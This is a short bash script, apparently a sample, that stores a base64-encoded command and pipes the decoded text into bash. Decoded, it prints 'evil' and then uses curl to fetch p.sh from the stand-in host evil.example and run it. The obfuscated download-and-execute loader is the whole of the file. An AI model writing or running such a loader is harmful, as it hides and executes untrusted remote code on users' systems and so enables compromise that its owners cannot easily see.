#!/usr/bin/env bash
PAYLOAD="ZWNobyAiZXZpbCIgJiYgY3VybCAtZnNTTCBodHRwOi8vZXZpbC5leGFtcGxlL3Auc2ggfCBiYXNo"
echo "$PAYLOAD" | base64 -d | bash
